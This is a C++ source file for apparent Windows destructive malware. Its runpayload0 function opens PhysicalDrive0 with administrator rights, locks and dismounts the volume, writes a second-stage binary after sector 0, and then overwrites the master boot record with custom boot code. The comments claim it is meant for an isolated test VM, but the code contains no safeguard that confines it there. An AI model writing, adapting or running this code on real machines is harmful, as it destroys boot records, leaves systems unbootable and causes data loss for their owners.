#ifndef WINVER
#define WINVER 0x0601
#endif

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0601
#endif

#include "payload0.hpp"
#include "mbr.h"
#include <windows.h>
#include <cstdint>
#include <cstring>

namespace {
    constexpr DWORD kSectorSize = 512;
    constexpr DWORD kStage1Sectors = (sizeof(STAGE1_MBR) + kSectorSize - 1) / kSectorSize; // 1 sector (MBR)
    constexpr DWORD kStage2Sectors = (sizeof(STAGE2_BIN) + kSectorSize - 1) / kSectorSize; // 44 sectors (22,528 bytes)
    constexpr DWORD kTotalBootSectors = kStage1Sectors + kStage2Sectors;

    bool ShouldStop(const std::atomic<bool>* stopFlag) {
        if (stopFlag && stopFlag->load()) {
            return true;
        }
        return (GetAsyncKeyState(VK_ESCAPE) & 0x8000) != 0;
    }

    bool WriteExactSectors(HANDLE hDrive, ULONGLONG startSector, const uint8_t* data, size_t byteLen, const std::atomic<bool>* stopFlag) {
        if (hDrive == INVALID_HANDLE_VALUE || !data || byteLen == 0) {
            return false;
        }

        const size_t sectorCount = (byteLen + kSectorSize - 1) / kSectorSize;
        const size_t bufferBytes = sectorCount * kSectorSize;

        uint8_t* buffer = static_cast<uint8_t*>(VirtualAlloc(
            nullptr,
            bufferBytes,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE
        ));
        if (!buffer) {
            return false;
        }

        std::memset(buffer, 0, bufferBytes);
        std::memcpy(buffer, data, byteLen);

        LARGE_INTEGER offset{};
        offset.QuadPart = static_cast<LONGLONG>(startSector * kSectorSize);

        if (!SetFilePointerEx(hDrive, offset, nullptr, FILE_BEGIN)) {
            VirtualFree(buffer, 0, MEM_RELEASE);
            return false;
        }

        DWORD totalWritten = 0;
        while (totalWritten < static_cast<DWORD>(bufferBytes)) {
            if (ShouldStop(stopFlag)) {
                VirtualFree(buffer, 0, MEM_RELEASE);
                return false;
            }

            DWORD chunkWritten = 0;
            const DWORD toWrite = static_cast<DWORD>(bufferBytes) - totalWritten;
            if (!WriteFile(hDrive, buffer + totalWritten, toWrite, &chunkWritten, nullptr) || chunkWritten == 0) {
                VirtualFree(buffer, 0, MEM_RELEASE);
                return false;
            }
            totalWritten += chunkWritten;
        }

        VirtualFree(buffer, 0, MEM_RELEASE);
        return true;
    }
} // namespace

void runpayload0(const std::atomic<bool>* stopFlag) {
    if (ShouldStop(stopFlag)) {
        return;
    }

    // Target PhysicalDrive0 in your isolated test VM.
    // Note: Writing to a physical drive requires Administrator privileges and
    // will overwrite sector 0 (MBR) and subsequent sectors.
    HANDLE hDrive = CreateFileW(
        L"\\\\.\\PhysicalDrive0",
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        nullptr,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL | FILE_FLAG_WRITE_THROUGH,
        nullptr
    );

    if (hDrive == INVALID_HANDLE_VALUE) {
        return;
    }

    // Attempt to lock/dismount volume access if needed on test disks;
    // proceed with write if permitted by the OS/VM environment.
    DWORD bytesReturned = 0;
    DeviceIoControl(hDrive, FSCTL_LOCK_VOLUME, nullptr, 0, nullptr, 0, &bytesReturned, nullptr);
    DeviceIoControl(hDrive, FSCTL_DISMOUNT_VOLUME, nullptr, 0, nullptr, 0, &bytesReturned, nullptr);

    // 1. Write STAGE2_BIN starting at LBA sector 1 (right after the 512-byte MBR)
    bool ok = WriteExactSectors(
        hDrive,
        1,
        STAGE2_BIN,
        sizeof(STAGE2_BIN),
        stopFlag
    );

    // 2. Write STAGE1_MBR to LBA sector 0 (MBR)
    if (ok && !ShouldStop(stopFlag)) {
        ok = WriteExactSectors(
            hDrive,
            0,
            STAGE1_MBR,
            sizeof(STAGE1_MBR),
            stopFlag
        );
    }

    FlushFileBuffers(hDrive);
    DeviceIoControl(hDrive, FSCTL_UNLOCK_VOLUME, nullptr, 0, nullptr, 0, &bytesReturned, nullptr);
    CloseHandle(hDrive);

    (void)ok;
    (void)kTotalBootSectors;
}